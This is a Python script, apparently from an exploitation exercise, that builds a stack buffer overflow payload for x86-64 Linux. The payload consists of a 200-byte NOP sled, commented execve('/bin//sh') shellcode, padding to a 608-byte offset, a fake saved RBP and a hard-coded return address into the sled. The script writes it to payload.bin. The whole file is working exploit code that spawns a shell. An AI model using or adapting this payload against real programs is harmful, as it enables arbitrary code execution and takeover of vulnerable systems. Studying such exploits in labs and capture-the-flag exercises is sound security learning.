import struct

# -----------------------------------------------------------------------
# SHELLCODE — execve("/bin//sh", NULL, NULL) for x86-64 Linux
#
# Syscall 0x3b (59) = execve
# rdi = pointer to "/bin//sh"   (filename)
# rsi = NULL                    (argv)
# rdx = NULL                    (envp)
# -----------------------------------------------------------------------
shellcode = (
    b"\x50"             # push rax          — align stack
    b"\x48\x31\xd2"     # xor rdx, rdx      — envp = NULL
    b"\x48\x31\xf6"     # xor rsi, rsi      — argv = NULL
    b"\x48\xbb"         # mov rbx, ...      — load "/bin//sh" into rbx:
    b"\x2f\x62\x69\x6e" #   "/bin"
    b"\x2f\x2f\x73\x68" #   "//sh"
    b"\x53"             # push rbx          — push string onto stack
    b"\x54"             # push rsp          — push pointer to string
    b"\x5f"             # pop rdi           — rdi = pointer to "/bin//sh"
    b"\xb0\x3b"         # mov al, 0x3b      — syscall number = 59
    b"\x0f\x05"         # syscall           — execve("/bin//sh", NULL, NULL)
)

# -----------------------------------------------------------------------
# NOP SLED — 200 × 0x90
# CPU executes these as no-ops and slides into the shellcode.
# Gives a 200-byte landing window so imprecise addressing still works.
# -----------------------------------------------------------------------
nop_sled = b"\x90" * 200

offset   = 608
junk     = b"A" * (offset - len(nop_sled) - len(shellcode))  # fill to RBP
rbp_pad  = b"B" * 8                                           # overwrite saved RBP

# Point to the middle of the NOP sled (+100) for a reliable landing
ret_addr = struct.pack("<Q", 0x7fffffffe260 + 100)

payload  = nop_sled + shellcode + junk + rbp_pad + ret_addr

with open("payload.bin", "wb") as f:
    f.write(payload)

print(f"NOP sled:  {len(nop_sled)} bytes")
print(f"Shellcode: {len(shellcode)} bytes")
print(f"Junk:      {len(junk)} bytes")
print(f"Total:     {len(payload)} bytes")
